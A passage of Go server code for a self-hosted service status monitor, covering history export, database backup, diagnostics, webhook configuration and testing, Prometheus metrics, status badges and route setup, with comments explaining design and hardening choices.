			if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' || r == '_' {
				return r
			}
			return '_'
		}, name)

		// Streamed row by row rather than accumulated. This is the only route
		// that reads a service's entire retained history, so on a busy service
		// with a long retention window the old slice was the largest single
		// allocation the process would make — and it was allocated per request.
		if format == "csv" {
			w.Header().Set("Content-Type", "text/csv")
			w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s-history.csv"`, safeName))
			cw := csv.NewWriter(w)
			_ = cw.Write([]string{"id", "status", "message", "timestamp"})
			for rows.Next() {
				var e StatusEvent
				if err := rows.Scan(&e.ID, &e.Status, &e.Message, &e.Timestamp); err != nil {
					continue
				}
				_ = cw.Write([]string{strconv.FormatInt(e.ID, 10), e.Status, csvSafe(e.Message), e.Timestamp})
			}
			cw.Flush()
			if err := rows.Err(); err != nil {
				log.Printf("handleExportServiceHistory rows error: %v", err)
			}
			return
		}

		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s-history.json"`, safeName))

		// Hand-framed rather than json.Encoder over a slice, for the same
		// reason: nothing here holds more than one event at a time.
		if _, err := io.WriteString(w, "["); err != nil {
			return
		}
		first := true
		enc := json.NewEncoder(w)
		for rows.Next() {
			var e StatusEvent
			if err := rows.Scan(&e.ID, &e.Status, &e.Message, &e.Timestamp); err != nil {
				continue
			}
			if !first {
				if _, err := io.WriteString(w, ","); err != nil {
					return
				}
			}
			first = false
			if err := enc.Encode(e); err != nil {
				return
			}
		}
		if err := rows.Err(); err != nil {
			log.Printf("handleExportServiceHistory rows error: %v", err)
		}
		_, _ = io.WriteString(w, "]")
	}
}

// handleBackup handles GET /api/backup. Uses SQLite's VACUUM INTO to produce
// a single consistent snapshot file (safe to read even while the live DB is
// under WAL-mode concurrent writes), streams it to the client, then removes
// the temporary file.
func handleBackup(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		tmpPath := fmt.Sprintf("%s/lantern-backup-%d.db", os.TempDir(), time.Now().UnixNano())
		defer os.Remove(tmpPath)

		if _, err := db.Exec(fmt.Sprintf("VACUUM INTO '%s'", tmpPath)); err != nil {
			log.Printf("handleBackup VACUUM INTO error: %v", err)
			writeError(w, http.StatusInternalServerError, "failed to snapshot database")
			return
		}

		f, err := os.Open(tmpPath)
		if err != nil {
			log.Printf("handleBackup open snapshot error: %v", err)
			writeError(w, http.StatusInternalServerError, "failed to read database snapshot")
			return
		}
		defer f.Close()

		info, err := f.Stat()
		if err != nil {
			log.Printf("handleBackup stat error: %v", err)
			writeError(w, http.StatusInternalServerError, "failed to read database snapshot")
			return
		}

		filename := fmt.Sprintf("lantern-backup-%s.db", time.Now().UTC().Format("20060102-150405"))
		w.Header().Set("Content-Type", "application/octet-stream")
		w.Header().Set("Content-Disposition", fmt.Sprintf(`attachment; filename="%s"`, filename))
		w.Header().Set("Content-Length", strconv.FormatInt(info.Size(), 10))
		if _, err := io.Copy(w, f); err != nil {
			log.Printf("handleBackup stream error: %v", err)
		}
	}
}

// handlePostDiagnostics handles POST /api/diagnostics.
func handlePostDiagnostics(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var req DiagnosticRunRequest
		if !decodeJSONBody(w, r, maxDiagnosticsBody, &req) {
			return
		}

		req.ServiceName = strings.TrimSpace(req.ServiceName)
		req.Title = strings.TrimSpace(req.Title)

		if req.ServiceName == "" {
			writeError(w, http.StatusBadRequest, "service_name is required")
			return
		}
		if req.Title == "" {
			writeError(w, http.StatusBadRequest, "title is required")
			return
		}
		if req.Content == "" {
			writeError(w, http.StatusBadRequest, "content is required")
			return
		}

		ts := parseTimestamp(req.Timestamp)

		scopedSvc := r.Context().Value(scopedServiceKey)
		if scopedSvc != nil && scopedSvc.(string) != req.ServiceName {
			writeError(w, http.StatusForbidden, "token not scoped for this service")
			return
		}

		var lastStatus string
		db.QueryRow("SELECT status FROM status_events WHERE service_name = ? ORDER BY id DESC LIMIT 1", req.ServiceName).Scan(&lastStatus)

		result, err := db.Exec(
			`INSERT INTO diagnostic_runs (service_name, title, content, timestamp) VALUES (?, ?, ?, ?)`,
			req.ServiceName, req.Title, req.Content, ts.Format(time.RFC3339),
		)
		if err != nil {
			log.Printf("handlePostDiagnostics db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}

		id, _ := result.LastInsertId()

		writeJSON(w, http.StatusCreated, map[string]int64{"id": id})
	}
}

// handleGetDiagnostics handles GET /api/diagnostics.
func handleGetDiagnostics(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query()
		serviceName := q.Get("service_name")
		limit := 20
		offset := 0

		if v := q.Get("limit"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 {
				limit = n
			}
		}
		if limit > 500 {
			limit = 500
		}
		if v := q.Get("offset"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n >= 0 {
				offset = n
			}
		}

		var (
			rows *sql.Rows
			err  error
		)

		if serviceName != "" {
			rows, err = db.Query(`
SELECT id, service_name, title, timestamp, created_at
FROM diagnostic_runs
WHERE service_name = ?
ORDER BY timestamp DESC, id DESC
LIMIT ? OFFSET ?`, serviceName, limit, offset)
		} else {
			rows, err = db.Query(`
SELECT id, service_name, title, timestamp, created_at
FROM diagnostic_runs
ORDER BY timestamp DESC, id DESC
LIMIT ? OFFSET ?`, limit, offset)
		}

		if err != nil {
			log.Printf("handleGetDiagnostics db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		runs := []DiagnosticRunSummary{}
		for rows.Next() {
			var d DiagnosticRunSummary
			if err := rows.Scan(&d.ID, &d.ServiceName, &d.Title, &d.Timestamp, &d.CreatedAt); err != nil {
				log.Printf("handleGetDiagnostics scan error: %v", err)
				continue
			}
			runs = append(runs, d)
		}
		if err := rows.Err(); err != nil {
			log.Printf("handleGetDiagnostics rows error: %v", err)
		}

		writeJSON(w, http.StatusOK, runs)
	}
}

// handleGetDiagnosticByID handles GET /api/diagnostics/{id}.
func handleGetDiagnosticByID(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		vars := mux.Vars(r)
		idStr := vars["id"]
		id, err := strconv.ParseInt(idStr, 10, 64)
		if err != nil {
			writeError(w, http.StatusBadRequest, "invalid diagnostic id")
			return
		}

		var d DiagnosticRunDetail
		err = db.QueryRow(`
SELECT id, service_name, title, content, timestamp, created_at
FROM diagnostic_runs WHERE id = ?`, id).Scan(
			&d.ID, &d.ServiceName, &d.Title, &d.Content, &d.Timestamp, &d.CreatedAt,
		)
		if err == sql.ErrNoRows {
			writeError(w, http.StatusNotFound, "diagnostic run not found")
			return
		}
		if err != nil {
			log.Printf("handleGetDiagnosticByID db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}

		writeJSON(w, http.StatusOK, d)
	}
}

// handleHealth handles GET /api/health.
func handleHealth() http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		writeJSON(w, http.StatusOK, map[string]string{
			"status":  "ok",
			"version": version,
		})
	}
}

// handlePrometheusMetrics handles GET /metrics in Prometheus text exposition
// format. Exempt from auth like /api/public/* — it only exposes what
// /api/public/services already exposes, and Prometheus scrapers don't
// typically send app-level bearer/basic auth.
// escapeMetricLabel renders a label value per the Prometheus text exposition
// format, which escapes exactly three things: backslash, double quote and
// newline.
//
// %q was used here, and Go's quoting is not Prometheus's: a service name with
// a non-ASCII or control character comes out as é or \x07, which no
// scraper understands. One such name made the whole /metrics page unparseable,
// taking every other service's metrics down with it.
func escapeMetricLabel(s string) string {
	r := strings.NewReplacer(`\`, `\\`, `"`, `\"`, "\n", `\n`)
	return r.Replace(s)
}

func handlePrometheusMetrics(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		rows, err := db.Query(`
SELECT s.service_name, s.status, COALESCE(g.group_name, '')
FROM status_events s
LEFT JOIN service_groups g ON s.service_name = g.service_name
WHERE s.id IN (SELECT MAX(id) FROM status_events GROUP BY service_name)
ORDER BY s.service_name ASC;`)
		if err != nil {
			http.Error(w, "database error", http.StatusInternalServerError)
			return
		}

		type svcRow struct{ name, status, group string }
		var services []svcRow
		for rows.Next() {
			var s svcRow
			if err := rows.Scan(&s.name, &s.status, &s.group); err != nil {
				continue
			}
			services = append(services, s)
		}
		rows.Close()

		var b strings.Builder

		b.WriteString("# HELP lantern_service_status Current status of the service (1 = up, 0 = not up)\n")
		b.WriteString("# TYPE lantern_service_status gauge\n")
		for _, s := range services {
			val := 0
			if s.status == "up" {
				val = 1
			}
			fmt.Fprintf(&b, "lantern_service_status{service=\"%s\",group=\"%s\"} %d\n", escapeMetricLabel(s.name), escapeMetricLabel(s.group), val)
		}

		b.WriteString("# HELP lantern_service_uptime_ratio Uptime ratio (0-1) over the given range\n")
		b.WriteString("# TYPE lantern_service_uptime_ratio gauge\n")
		for _, s := range services {
			up7, up30 := getCachedOrComputeServiceMetrics(db, s.name)
			fmt.Fprintf(&b, "lantern_service_uptime_ratio{service=\"%s\",range=\"7d\"} %.4f\n", escapeMetricLabel(s.name), up7/100)
			fmt.Fprintf(&b, "lantern_service_uptime_ratio{service=\"%s\",range=\"30d\"} %.4f\n", escapeMetricLabel(s.name), up30/100)
		}

		b.WriteString("# HELP lantern_incident_count Distinct down/degraded incidents in the last 30 days\n")
		b.WriteString("# TYPE lantern_incident_count gauge\n")
		since30d := time.Now().UTC().Add(-30 * 24 * time.Hour)
		for _, s := range services {
			fmt.Fprintf(&b, "lantern_incident_count{service=\"%s\"} %d\n", escapeMetricLabel(s.name), countRecentIncidents(db, s.name, since30d))
		}

		w.Header().Set("Content-Type", "text/plain; version=0.0.4; charset=utf-8")
		w.Write([]byte(b.String()))
	}
}

// ---------------------------------------------------------------------------
// SPA / Static file handler
// ---------------------------------------------------------------------------

// spaHandler serves files from the static directory and falls back to
// index.html for any path that does not correspond to an existing file.
// This enables client-side routing in the single-page application.
type spaHandler struct {
	staticDir http.Dir
}

func (h spaHandler) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if strings.HasPrefix(r.URL.Path, "/api/") {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusNotFound)
		_ = json.NewEncoder(w).Encode(map[string]string{"error": "API endpoint not found"})
		return
	}

	w.Header().Set("Cache-Control", "no-cache, no-store, must-revalidate")
	w.Header().Set("Pragma", "no-cache")
	w.Header().Set("Expires", "0")

	// Attempt to open the requested path inside the static directory.
	path := r.URL.Path
	f, err := h.staticDir.Open(path)
	if err != nil {
		// Not a real file — serve the shell so the SPA can route it itself.
		//
		// Served through h.staticDir rather than http.ServeFile with a literal
		// "static/index.html": that path was resolved against the process
		// working directory, so running the binary from anywhere other than the
		// repository root turned every client-side route into a 404 while the
		// API kept working — a confusing failure to diagnose.
		idx, ierr := h.staticDir.Open("/index.html")
		if ierr != nil {
			http.Error(w, "dashboard assets not found", http.StatusNotFound)
			return
		}
		defer idx.Close()
		st, serr := idx.Stat()
		if serr != nil {
			http.Error(w, "dashboard assets not readable", http.StatusInternalServerError)
			return
		}
		http.ServeContent(w, r, "index.html", st.ModTime(), idx)
		return
	}
	defer f.Close()

	// Let the standard file server handle the rest.
	http.FileServer(h.staticDir).ServeHTTP(w, r)
}

// ---------------------------------------------------------------------------
// Router setup
// ---------------------------------------------------------------------------

// setupRoutes builds and returns the application router.

type WebhookChannelInfo struct {
	Configured bool   `json:"configured"`
	URL        string `json:"url"`
	Source     string `json:"source"` // "db", "env", "none"
}

// handleGetWebhooks handles GET /api/webhooks.
func handleGetWebhooks(db *sql.DB, cfg *Config) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		channels := []string{"discord", "telegram", "gotify", "generic"}
		resp := make(map[string]WebhookChannelInfo)
		for _, ch := range channels {
			u, src := getEffectiveWebhookURL(db, cfg, ch)
			resp[ch] = WebhookChannelInfo{
				Configured: u != "",
				URL:        u,
				Source:     src,
			}
		}
		writeJSON(w, http.StatusOK, resp)
	}
}

// handlePutWebhooks handles PUT and POST /api/webhooks to save webhook URLs in DB.
// validateWebhookURL checks a stored webhook target before it is ever POSTed to.
//
// Deliberately only a scheme and shape check. Blocking private or loopback
// addresses would be the usual SSRF advice and is wrong here: a self-hosted
// Gotify or ntfy on 192.168.x.x is the *normal* configuration for a homelab
// tool — LANTERN_WEBHOOK_GOTIFY exists precisely for it. What is never
// legitimate is a non-HTTP scheme, which is what turns "send a POST" into
// reading a local file or speaking some other protocol at an internal port.
func validateWebhookURL(raw string) error {
	u, err := url.Parse(raw)
	if err != nil {
		return fmt.Errorf("webhook URL is not a valid URL")
	}
	if u.Scheme != "http" && u.Scheme != "https" {
		return fmt.Errorf("webhook URL must be http:// or https://")
	}
	if u.Host == "" {
		return fmt.Errorf("webhook URL has no host")
	}
	return nil
}

func handlePutWebhooks(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var req map[string]string
		if !decodeJSONBody(w, r, maxConfigBody, &req) {
			return
		}

		validChannels := map[string]bool{"discord": true, "telegram": true, "gotify": true, "generic": true}

		saveChannel := func(ch, rawURL string) error {
			ch = strings.ToLower(strings.TrimSpace(ch))
			if !validChannels[ch] {
				return fmt.Errorf("invalid channel: %s", ch)
			}
			raw := strings.TrimSpace(rawURL)
			if raw == "" {
				_, err := db.Exec("DELETE FROM webhook_configs WHERE channel = ?", ch)
				return err
			}
			if err := validateWebhookURL(raw); err != nil {
				return err
			}
			_, err := db.Exec(`INSERT INTO webhook_configs (channel, url) VALUES (?, ?)
				ON CONFLICT(channel) DO UPDATE SET url = excluded.url`, ch, raw)
			return err
		}

		var touched []string

		// Single channel payload: { "channel": "discord", "url": "..." }
		if ch, ok := req["channel"]; ok {
			if err := saveChannel(ch, req["url"]); err != nil {
				writeError(w, http.StatusBadRequest, err.Error())
				return
			}
			touched = append(touched, strings.ToLower(strings.TrimSpace(ch)))
		} else {
			// Multi-channel map: { "discord": "...", "telegram": "..." }
			for ch, rawURL := range req {
				if err := saveChannel(ch, rawURL); err != nil {
					writeError(w, http.StatusBadRequest, err.Error())
					return
				}
				touched = append(touched, strings.ToLower(strings.TrimSpace(ch)))
			}
		}

		// Only the channel names are recorded, never the URLs — a webhook URL
		// is itself a credential (see isProtectedEndpoint's note on this route).
		sort.Strings(touched)
		recordAudit(db, r, "webhook_config_change", strings.Join(touched, ","), true, "")

		writeJSON(w, http.StatusOK, map[string]string{"status": "ok", "message": "webhook configurations updated"})
	}
}

// webhookTestClient bounds the manual "send a test notification" call.
var webhookTestClient = &http.Client{Timeout: 10 * time.Second}

// handleTestWebhook handles POST /api/webhooks/test.
func handleTestWebhook(db *sql.DB, cfg *Config) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Channel string `json:"channel"`
		}
		if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, maxConfigBody)).Decode(&req); err != nil {
			req.Channel = "all"
		}
		if req.Channel == "" {
			req.Channel = "all"
		}
		req.Channel = strings.ToLower(strings.TrimSpace(req.Channel))

		results := make(map[string]map[string]any)
		testMsg := "🔆 Lantern Test Webhook: Notifications are working correctly!"

		doTest := func(name string, payload any) {
			if req.Channel != "all" && req.Channel != name {
				return
			}
			url, src := getEffectiveWebhookURL(db, cfg, name)
			if url == "" {
				results[name] = map[string]any{"attempted": false, "source": "none", "message": "Webhook URL not configured"}
				return
			}

			body, _ := json.Marshal(payload)
			// http.Post uses http.DefaultClient, which has no timeout at all —
			// a webhook endpoint that accepts the connection and then never
			// answers would pin this handler indefinitely. The dispatcher
			// beside it has always used a bounded client; this now matches.
			resp, err := webhookTestClient.Post(url, "application/json", bytes.NewBuffer(body))
			if err != nil {
				results[name] = map[string]any{"attempted": true, "success": false, "source": src, "message": redactURLError(err)}
				return
			}
			defer resp.Body.Close()
			results[name] = map[string]any{"attempted": true, "success": resp.StatusCode < 400, "source": src, "status_code": resp.StatusCode}
		}

		doTest("discord", map[string]string{"content": testMsg})
		doTest("telegram", map[string]string{"text": testMsg})
		doTest("gotify", map[string]string{"title": "Lantern Alert", "message": testMsg})
		doTest("generic", map[string]string{"content": testMsg})

		writeJSON(w, http.StatusOK, map[string]any{"status": "ok", "results": results})
	}
}

// WebhookDelivery is one row returned by GET /api/webhooks/deliveries.
type WebhookDelivery struct {
	ID          int64  `json:"id"`
	Channel     string `json:"channel"`
	ServiceName string `json:"service_name"`
	OldStatus   string `json:"old_status"`
	NewStatus   string `json:"new_status"`
	Success     bool   `json:"success"`
	HTTPStatus  int    `json:"http_status"`
	Error       string `json:"error"`
	CreatedAt   string `json:"created_at"`
}

// handleGetWebhookDeliveries handles GET /api/webhooks/deliveries.
// Surfaces recent delivery attempts (success and failure) so a slow or
// unreachable endpoint is visible instead of silently swallowed.
func handleGetWebhookDeliveries(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		limit := 20
		if v := r.URL.Query().Get("limit"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 200 {
				limit = n
			}
		}

		rows, err := db.Query(`
SELECT id, channel, service_name, COALESCE(old_status,''), COALESCE(new_status,''), success, COALESCE(http_status,0), COALESCE(error,''), created_at
FROM webhook_deliveries
ORDER BY id DESC
LIMIT ?`, limit)
		if err != nil {
			log.Printf("handleGetWebhookDeliveries db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		deliveries := []WebhookDelivery{}
		for rows.Next() {
			var d WebhookDelivery
			var success int
			if err := rows.Scan(&d.ID, &d.Channel, &d.ServiceName, &d.OldStatus, &d.NewStatus, &success, &d.HTTPStatus, &d.Error, &d.CreatedAt); err != nil {
				continue
			}
			d.Success = success == 1
			deliveries = append(deliveries, d)
		}

		writeJSON(w, http.StatusOK, deliveries)
	}
}

// ActivityEvent is one row in the cross-service activity feed: either a
// status change or a webhook delivery attempt.
type ActivityEvent struct {
	Type        string `json:"type"` // "status_change" or "webhook_delivery"
	ServiceName string `json:"service_name"`
	Status      string `json:"status,omitempty"`
	Message     string `json:"message,omitempty"`
	Channel     string `json:"channel,omitempty"`
	Success     *bool  `json:"success,omitempty"`
	HTTPStatus  int    `json:"http_status,omitempty"`
	Error       string `json:"error,omitempty"`
	Timestamp   string `json:"timestamp"`
}

// handleGetActivity handles GET /api/activity — a chronological feed of
// every status change and webhook delivery attempt across all services,
// merged and sorted by timestamp.
func handleGetActivity(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		limit := 50
		if v := r.URL.Query().Get("limit"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 200 {
				limit = n
			}
		}

		events := []ActivityEvent{}

		statusRows, err := db.Query(`SELECT service_name, status, COALESCE(message,''), timestamp FROM status_events ORDER BY id DESC LIMIT ?`, limit)
		if err != nil {
			log.Printf("handleGetActivity status_events query error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		for statusRows.Next() {
			var e ActivityEvent
			e.Type = "status_change"
			if err := statusRows.Scan(&e.ServiceName, &e.Status, &e.Message, &e.Timestamp); err != nil {
				continue
			}
			events = append(events, e)
		}
		statusRows.Close()

		whRows, err := db.Query(`SELECT channel, service_name, success, COALESCE(http_status,0), COALESCE(error,''), created_at FROM webhook_deliveries ORDER BY id DESC LIMIT ?`, limit)
		if err != nil {
			log.Printf("handleGetActivity webhook_deliveries query error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		for whRows.Next() {
			var e ActivityEvent
			var success int
			e.Type = "webhook_delivery"
			if err := whRows.Scan(&e.Channel, &e.ServiceName, &success, &e.HTTPStatus, &e.Error, &e.Timestamp); err != nil {
				continue
			}
			s := success == 1
			e.Success = &s
			events = append(events, e)
		}
		whRows.Close()

		sort.Slice(events, func(i, j int) bool { return events[i].Timestamp > events[j].Timestamp })
		if len(events) > limit {
			events = events[:limit]
		}

		writeJSON(w, http.StatusOK, events)
	}
}

// GroupSummary represents a service group, the number of services in it, and
// an aggregate rollup of its members' health.
type GroupSummary struct {
	Name  string `json:"name"`
	Count int    `json:"count"`
	// Status is the worst-case status across the group's member services
	// (down > degraded > up > unknown) — the same ranking statusPriority
	// uses to pick the dominant status for a heartbeat strip bucket.
	Status string `json:"status"`
	// Maintenance is true if any member service currently has maintenance
	// mode enabled.
	Maintenance bool `json:"maintenance"`
}

// handleGetGroups handles GET /api/groups.
func handleGetGroups(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		rows, err := db.Query(`
			SELECT COALESCE(g.group_name, ''), s.status, COALESCE(mt.enabled, 0)
			FROM status_events s
			LEFT JOIN service_groups g ON s.service_name = g.service_name
			LEFT JOIN service_maintenance mt ON s.service_name = mt.service_name
			WHERE s.id IN (SELECT MAX(id) FROM status_events GROUP BY service_name);
		`)
		if err != nil {
			log.Printf("handleGetGroups db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		type groupAgg struct {
			count       int
			status      string
			maintenance bool
		}
		aggs := map[string]*groupAgg{}
		var order []string

		for rows.Next() {
			var name, status string
			var maint int
			if err := rows.Scan(&name, &status, &maint); err != nil {
				continue
			}
			if name == "" {
				continue
			}
			a, ok := aggs[name]
			if !ok {
				a = &groupAgg{status: "unknown"}
				aggs[name] = a
				order = append(order, name)
			}
			a.count++
			if maint == 1 {
				a.maintenance = true
			}
			if statusPriority(status) > statusPriority(a.status) {
				a.status = status
			}
		}
		if err := rows.Err(); err != nil {
			log.Printf("handleGetGroups rows error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}

		sort.Strings(order)
		groups := []GroupSummary{}
		for _, name := range order {
			a := aggs[name]
			groups = append(groups, GroupSummary{
				Name:        name,
				Count:       a.count,
				Status:      a.status,
				Maintenance: a.maintenance,
			})
		}
		writeJSON(w, http.StatusOK, groups)
	}
}

// handlePutServiceGroup handles PUT /api/services/{name}/group.
func handlePutServiceGroup(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		vars := mux.Vars(r)
		name := strings.TrimSpace(vars["name"])
		if name == "" {
			writeError(w, http.StatusBadRequest, "service name is required")
			return
		}

		scopedSvc := r.Context().Value(scopedServiceKey)
		if scopedSvc != nil && scopedSvc.(string) != name {
			writeError(w, http.StatusForbidden, "token not scoped for this service")
			return
		}

		var req struct {
			Group     string `json:"group"`
			GroupName string `json:"group_name"`
		}
		if !decodeJSONBody(w, r, maxConfigBody, &req) {
			return
		}
		group := strings.TrimSpace(req.Group)
		if group == "" {
			group = strings.TrimSpace(req.GroupName)
		}

		_, err := db.Exec(`INSERT INTO service_groups (service_name, group_name, updated_at) VALUES (?, ?, CURRENT_TIMESTAMP)
			ON CONFLICT(service_name) DO UPDATE SET group_name = excluded.group_name, updated_at = CURRENT_TIMESTAMP`,
			name, group)
		if err != nil {
			log.Printf("handlePutServiceGroup db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		recordAudit(db, r, "service_group_change", name, true, "group="+group)

		writeJSON(w, http.StatusOK, map[string]string{
			"status":       "ok",
			"service_name": name,
			"group_name":   group,
		})
	}
}

// shouldNotify decides whether a recorded status transition is worth a webhook.
// prev1 is the status immediately before `current`, prev2 the one before that;
// "" means no such event exists yet.
//
// Down alerts are flap-dampened: a lone "down" beat between healthy ones is
// often a blip, so the alert waits for a second consecutive down and fires
// exactly once per episode. A recovery is only announced if the down episode
// that preceded it was itself announced, so a single-beat flap produces no
// traffic at all rather than a spurious "recovered" message.
func shouldNotify(prev2, prev1, current string) (bool, string) {
	// A service's very first recorded event is a baseline, not a transition.
	if prev1 == "" {
		return false, ""
	}

	switch {
	case current == "down":
		// Second consecutive down confirms the outage. prev2 != "down" keeps
		// this to one alert per episode instead of one per check.
		if prev1 == "down" && prev2 != "down" {
			return true, "down"
		}
		return false, ""

	case prev1 == "down":
		// Leaving a down state. Only meaningful if the outage was announced,
		// which means it reached two consecutive downs.
		if prev2 == "down" {
			return true, "recovery"
		}
		return false, ""

	default:
		// Everything else (up <-> degraded, maintenance, ...) keeps the
		// original behaviour: report any change in status immediately.
		if prev1 != current {
			return true, "change"
		}
		return false, ""
	}
}

// fetchPrevTwoStatuses returns the two most recent statuses for a service,
// newest first, as (prev1, prev2). Missing entries come back as "".
// Ordered by id (insertion order) rather than timestamp: dampening reasons
// about the checks actually observed, so a backfilled timestamp must not
// reshuffle the alert decision.
func fetchPrevTwoStatuses(db *sql.DB, serviceName string) (string, string) {
	rows, err := db.Query(
		"SELECT status FROM status_events WHERE service_name = ? ORDER BY id DESC LIMIT 2",
		serviceName)
	if err != nil {
		return "", ""
	}
	defer rows.Close()

	var out []string
	for rows.Next() {
		var s string
		if err := rows.Scan(&s); err == nil {
			out = append(out, s)
		}
	}
	switch len(out) {
	case 0:
		return "", ""
	case 1:
		return out[0], ""
	default:
		return out[0], out[1]
	}
}

// badgeColorForStatus maps a service status to its badge fill colour.
// Anything unrecognised (maintenance, stale, unknown, "") is neutral grey.
func badgeColorForStatus(status string) string {
	switch status {
	case "up":
		return "#10B981"
	case "down":
		return "#F43F5E"
	case "degraded":
		return "#F59E0B"
	default:
		return "#6B7280"
	}
}

// handleBadge serves GET /api/badge/{service}.svg: a small shields-style SVG
// showing a service's current status, for embedding in a README.
//
// Registered on the root router rather than the /api subrouter because
// jsonMiddleware would otherwise stamp Content-Type: application/json onto
// the SVG, and allowlisted in authMiddleware so an embedded badge still
// renders for anonymous readers.
func handleBadge(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		name := mux.Vars(r)["service"]

		// Maintenance outranks the last recorded check, matching how the
		// dashboard itself labels a service that is intentionally offline.
		status := "unknown"
		var maint int
		if err := db.QueryRow("SELECT enabled FROM service_maintenance WHERE service_name = ?", name).Scan(&maint); err == nil && maint == 1 {
			status = "maintenance"
		} else {
			var s string
			if err := db.QueryRow(
				"SELECT status FROM status_events WHERE service_name = ? ORDER BY id DESC LIMIT 1",
				name).Scan(&s); err == nil && s != "" {
				status = s
			}
		}

		// Cap the label so a long path segment cannot produce an absurd badge.
		// By runes, not bytes: a byte slice through a multi-byte character
		// leaves invalid UTF-8, and an SVG carrying it does not render at all.
		label := name
		if r := []rune(label); len(r) > 40 {
			label = string(r[:40])
		}

		// Rough Verdana 11px advance; exact metrics are unnecessary for a badge.
		// Counted in runes: len() is bytes, so a name with any non-ASCII
		// character sized the badge for a string longer than the one drawn.
		labelW := utf8.RuneCountInString(label)*7 + 12
		valueW := utf8.RuneCountInString(status)*7 + 12
		totalW := labelW + valueW

		// The service name arrives from the URL path, so both strings are
		// escaped before landing in SVG text nodes and attributes.
		esc := html.EscapeString
		svg := fmt.Sprintf(`<svg xmlns="http://www.w3.org/2000/svg" width="%d" height="20" role="img" aria-label="%s: %s">
<title>%s: %s</title>
<linearGradient id="s" x2="0" y2="100%%"><stop offset="0" stop-color="#bbb" stop-opacity=".1"/><stop offset="1" stop-opacity=".1"/></linearGradient>
<clipPath id="r"><rect width="%d" height="20" rx="3" fill="#fff"/></clipPath>
<g clip-path="url(#r)">
<rect width="%d" height="20" fill="#3F3F46"/>
<rect x="%d" width="%d" height="20" fill="%s"/>
<rect width="%d" height="20" fill="url(#s)"/>
</g>
<g fill="#fff" text-anchor="middle" font-family="Verdana,DejaVu Sans,Geneva,sans-serif" font-size="11">
<text x="%d" y="15" fill="#010101" fill-opacity=".3">%s</text>
<text x="%d" y="14">%s</text>
<text x="%d" y="15" fill="#010101" fill-opacity=".3">%s</text>
<text x="%d" y="14">%s</text>
</g>
</svg>`,
			totalW, esc(label), esc(status),
			esc(label), esc(status),
			totalW,
			labelW,
			labelW, valueW, badgeColorForStatus(status),
			totalW,
			labelW/2, esc(label),
			labelW/2, esc(label),
			labelW+valueW/2, esc(status),
			labelW+valueW/2, esc(status))

		w.Header().Set("Content-Type", "image/svg+xml; charset=utf-8")
		w.Header().Set("Cache-Control", "no-cache, no-store, must-revalidate")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(svg))
	}
}

// isPublicCORSPath reports whether a path is part of the anonymous surface
// that is meant to be readable from another origin: the status-page API, the
// embeddable badge, and the Prometheus endpoint. It is deliberately the same
// set authExemptPath opens, minus the login routes and the static shell —
// those are same-origin by nature and gain nothing from a CORS header.
func isPublicCORSPath(p string) bool {
	return strings.HasPrefix(p, "/api/public/") ||
		strings.HasPrefix(p, "/api/badge/") ||
		p == "/metrics"
}

// corsExtraAllowedOrigins is an optional allowlist from
// LANTERN_ALLOWED_ORIGINS (comma-separated, e.g.
// "https://home.example.com"), for reaching the gated API from another origin.
// Empty — the default — means same-origin only.
var corsExtraAllowedOrigins = func() map[string]bool {
	out := map[string]bool{}
	for _, o := range strings.Split(os.Getenv("LANTERN_ALLOWED_ORIGINS"), ",") {
		if o = strings.ToLower(strings.TrimSpace(o)); o != "" {
			out[o] = true
		}
	}
	return out
}()

func setupRoutes(db *sql.DB, cfg *Config, dispatcher *webhookDispatcher, hub *wsHub, scheduler *monitorScheduler) http.Handler {
	r := mux.NewRouter()

	// --- WebSocket routes (registered outside jsonMiddleware; the upgrade
	// handshake writes its own headers via Hijack) ---
	r.Handle("/ws", handleWS(hub)).Methods(http.MethodGet)
	// Deliberately a different hub, not the same one: /ws is gated and
	// /api/public/ws is not, so they must not share a payload.
	r.Handle("/api/public/ws", handleWS(hub.public)).Methods(http.MethodGet)

	// --- Prometheus metrics (plain text, not JSON — registered outside
